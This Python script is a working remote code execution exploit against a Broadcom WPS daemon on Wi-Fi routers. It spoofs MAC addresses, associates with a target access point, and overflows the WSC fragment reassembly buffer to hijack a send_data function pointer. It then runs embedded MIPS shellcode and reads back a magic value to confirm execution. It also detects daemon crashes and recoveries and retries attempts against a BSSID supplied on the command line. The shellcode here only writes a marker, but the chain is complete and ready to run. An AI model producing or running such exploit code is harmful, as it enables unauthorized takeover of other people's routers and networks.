#!/usr/bin/env python3
"""Hunt for a WPS session window, then fire the magic shellcode in the same breath.

Per attempt: brand-new forged MAC -> assoc -> enter_wps. The instant a WSC_START
arrives (the daemon's single STA slot accepting a station), the script runs:

  reset   frag1 MF(12) + frag2 final(12)     -> totals zero
  hijack  frag A 1398 zeros (MF|LF)          -> copy at frags+14, staged code at +16
          frag B 696 zeros (MF)              -> send_data <- frags+16, FACK runs it
  read    stage1/stage2/FACK at 0x81f0d7d0    -> expect 1337c0de

Only the magic readback counts as success. Silence after frag B is classified
with the shared health gate instead of being reported as execution: the probe
polls the daemon back up and distinguishes "it answered again straight away"
(a lost frame) from "it was gone and came back" (a crash) from "it never came
back" (inconclusive).

Fresh MACs are not free: the AP holds one STA slot for roughly two to four
minutes, so churning faster than that cannot open a window that is not already
open. ``--min-interval`` enforces a floor.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import random
import sys
import time
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from probe_dump import Reader, trigger_sweep  # noqa: E402
from wifit3_wpsplinter import _u32, _wsc  # noqa: E402
import probe_health  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402

FRAG_MAX = 1398
FRAG_B_START = 14 + FRAG_MAX
SEND_DATA_OFF = 0x838
FRAG_B_LEN = SEND_DATA_OFF + 4 - FRAG_B_START
FRAGS_ADDR = 0x81f0cfac
CODE_ADDR = FRAGS_ADDR + 16
MAGIC_ADDR = FRAGS_ADDR + 0x824
MAGIC = b"\x13\x37\xc0\xde"

SHELLCODE = [
    0x3C081337,  # lui  t0, 0x1337
    0x3508C0DE,  # ori  t0, t0, 0xc0de
    0x3C0A81F0,  # lui  t2, 0x81f0
    0x354AD7D0,  # ori  t2, t2, 0xd7d0      magic address
    0xAD480000,  # sw   t0, 0(t2)
    0x3C0D81F0,  # lui  t5, 0x81f0
    0x35ADCFAC,  # ori  t5, t5, 0xcfac      frags_received
    0xADA00800,  # sw   zero, 0x800(t5)     total_bytes = 0
    0xADA00804,  # sw   zero, 0x804(t5)     total_received = 0
    0xADA0080C,  # sw   zero, 0x80c(t5)     frag_size = 0
    0x3C0E81F0,  # lui  t6, 0x81f0
    0x35CEC7A8,  # ori  t6, t6, 0xc7a8      msg_to_send
    0xADAE0808,  # sw   t6, 0x808(t5)       next_frag = msg_to_send
    0x3C0B80D7,  # lui  t3, 0x80d7
    0x356B7590,  # ori  t3, t3, 0x7590      original send_data
    0x3C0C81F0,  # lui  t4, 0x81f0
    0x358CD7E4,  # ori  t4, t4, 0xd7e4      send_data field
    0xAD8B0000,  # sw   t3, 0(t4)           restore send_data
    0x03E00008,  # jr   ra
    0x00000000,  # nop
]
SHELLCODE_BYTES = b"".join(w.to_bytes(4, "big") for w in SHELLCODE)


def fresh_mac(bssid: bytes) -> str:
    while True:
        b = bytes([0x02, random.randrange(256), random.randrange(256),
                   random.randrange(256), random.randrange(256), random.randrange(256)])
        if b != bssid:
            return ":".join("%02x" % x for x in b)


async def fack(transport, wait):
    deadline = time.monotonic() + wait
    while (rem := deadline - time.monotonic()) > 0:
        ev = await next_event(transport, min(0.5, rem))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return None
        if ev.eap is not None and ev.eap.wsc_opcode == M.WSC_FRAG_ACK:
            return ev
    return None


async def magic_read(reader: Reader):
    stage = "stage1 frag1"
    total_len = 0x808 - 14
    payload = bytearray(b"\x41" * total_len)
    payload[0x804 - 14:0x808 - 14] = _u32(0x808 - 644)
    reader.t.drain()
    await reader.send(_wsc(reader.bump(), bytes(payload[:FRAG_MAX]), declared=0xFFFF, mf=True))
    if await reader.fack() is None:
        print(f"    read died at {stage}")
        return None
    stage = "stage1 frag2"
    await reader.send(_wsc(reader.bump(), bytes(payload[FRAG_MAX:]), mf=True))
    if await reader.fack() is None:
        print(f"    read died at {stage}")
        return None
    stage = "stage2"
    stage2 = _u32(MAGIC_ADDR - FRAG_MAX) + _u32(FRAG_MAX + 8)
    await reader.send(_wsc(reader.bump(), stage2, mf=True))
    if await reader.fack() is None:
        print(f"    read died at {stage}")
        return None
    reader.t.drain()
    stage = "stage3 leak"
    await reader.send(_wsc(reader.bump(), b"", opcode=M.WSC_FRAG_ACK))
    lev = await reader.leak(reader.tx_id, 8)
    if lev is None or lev.eap is None:
        print(f"    read died at {stage}")
        return None
    return bytes(lev.eap.raw_wsc_attrs[:8])


async def attempt(iface, ap, bssid, cfg) -> str:
    mac = fresh_mac(bssid)
    fake = await iface.set_fake_mac(mac, bssid)
    if fake is None:
        return "retry"
    our = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our, bssid, payload))

    async def open_session():
        _ident, wsc, early = await enter_wps(transport, send)
        return None if (early is not None or wsc is None) else wsc

    health = probe_health.WpsHealth(
        lambda: assoc.associate(attempts=2), open_session, send,
        lambda w: fack(transport, w), wait=cfg.wait,
        build_cap=lambda sid: _wsc(sid, b"\x00" * 12, declared=0x800, mf=True))

    try:
        setup_start = time.monotonic()
        if not await assoc.associate(attempts=2):
            return "retry"
        ident, wsc, early = await enter_wps(transport, send)
        if early is not None or wsc is None:
            return "retry"
        setup_elapsed = time.monotonic() - setup_start
        print(f"    window open on {mac} (start={wsc})")

        reader = Reader(transport, send, cfg.wait, print, session_id=wsc)

        async def resession() -> bool:
            if not await assoc.associate(attempts=2):
                return False
            _ident, new_wsc, early = await enter_wps(transport, send)
            if early is not None or new_wsc is None:
                return False
            reader.session_started(new_wsc)
            return True

        if not await reader.ensure_clean(resession):
            print("    could not reach a clean session")
            return "retry"

        frag_a = bytearray(FRAG_MAX)
        frag_a[2:2 + len(SHELLCODE_BYTES)] = SHELLCODE_BYTES
        frag_b = bytearray(FRAG_B_LEN)
        frag_b[0x800 - FRAG_B_START:0x804 - FRAG_B_START] = _u32(0xFFFF)
        frag_b[SEND_DATA_OFF - FRAG_B_START:SEND_DATA_OFF - FRAG_B_START + 4] = _u32(CODE_ADDR)

        ev = None
        for try_i in range(2):
            if try_i:
                # frag A may have been accepted with its FACK lost; reset the
                # reassembly instead of continuing at the new session's id.
                if not await reader.ensure_clean(resession):
                    return "retry"
                await asyncio.sleep(0.15)
            transport.drain()
            await send(_wsc(reader.bump(), bytes(frag_a), declared=0xFFFF, mf=True))
            ev = await reader.fack()
            if ev is not None:
                break
        if ev is None:
            print("    frag A silent")
            return "retry"

        transport.drain()
        await send(_wsc(reader.bump(), bytes(frag_b), mf=True))
        if cfg.trigger_sweep:
            # The pointer can be planted without the FACK path having run it.
            # Sweep ids and re-associate; any accepted frame drives it. After
            # that a "did it answer" check means nothing -- the sweep itself
            # provokes answers -- so go straight to the health gate.
            await trigger_sweep(
                send, reader.tx_id, wait=cfg.wait / 6, log=print,
                reassoc=lambda: assoc.associate(attempts=2))
            post = None
        else:
            await asyncio.sleep(0.4)
            post = await reader.fack(1.0)
        if post is not None:
            print("    frag B post-FACK: answered (copy missed send_data)")
        else:
            gap = await health.wait_for_recovery(window=cfg.recover_window,
                                                 poll=cfg.poll,
                                                 baseline=setup_elapsed)
            verdict = probe_health.classify(gap, cfg.grace)
            if verdict == probe_health.RECOVERED:
                print(f"    frag B: daemon gone for {gap:.1f}s then back "
                      f"({verdict}) — consistent with the stub running")
                # The health check opened its own WPS session and left a cap
                # fragment behind; reset and reseed before the verification
                # read so its ids and geometry line up.
                if not await reader.ensure_clean(resession):
                    return "retry"
            elif verdict == probe_health.MISSED:
                print(f"    frag B: answered again after {gap:.1f}s "
                      f"({verdict}) — lost frame, not execution")
                return "retry"
            else:
                print(f"    frag B: {verdict} — inconclusive, check the AP by hand")
                return "retry"
        print("    checking magic")
        data = await magic_read(reader)
        if data is not None:
            print(f"    read back: {data.hex()}")
            if data[:4] == MAGIC:
                return "win"
        else:
            print("    magic read failed")
        return "retry"
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass


async def run(cfg) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=cfg.bssid.lower(), ssid=cfg.ssid, channel=cfg.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    print(f"[*] hunting {ap.bssid} ch{ap.channel}; {cfg.attempts} attempts")
    try:
        for i in range(1, cfg.attempts + 1):
            print(f"[*] attempt {i}")
            try:
                outcome = await attempt(iface, ap, bssid, cfg)
            except Exception as exc:
                print(f"    error: {exc}")
                outcome = "retry"
            if outcome == "win":
                print("[+] MAGIC PRESENT — shellcode executed on the router")
                return 0
            delay = cfg.interval if cfg.interval else 0.5 + random.random() * 2
            await asyncio.sleep(max(delay, cfg.min_interval))
        print("[-] attempts exhausted; no open window")
        return 1
    finally:
        try:
            await iface.set_channel(ap.channel)
        except Exception:
            pass
        try:
            await iface.close()
        except Exception:
            pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--attempts", type=int, default=25)
    parser.add_argument("--wait", type=float, default=4.0)
    parser.add_argument("--trigger-sweep", action="store_true",
                        help="after frag B, fire a spread of EAP ids plus a "
                             "re-association before the health gate")
    parser.add_argument("--interval", type=float, default=0.0,
                        help="pause between attempts; 0 = randomised 0.5-2.5 s")
    parser.add_argument("--min-interval", type=float, default=2.0,
                        help="floor on the pause; the AP holds one STA slot for 2-4 min")
    parser.add_argument("--grace", type=float, default=probe_health.DEFAULT_GRACE,
                        help="silence shorter than this is a lost frame, not a crash")
    parser.add_argument("--recover-window", type=float, default=probe_health.DEFAULT_WINDOW,
                        help="how long to poll for the daemon to come back")
    parser.add_argument("--poll", type=float, default=probe_health.DEFAULT_POLL,
                        help="seconds between recovery polls")
    args = parser.parse_args()
    logging.basicConfig(level=logging.WARNING, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
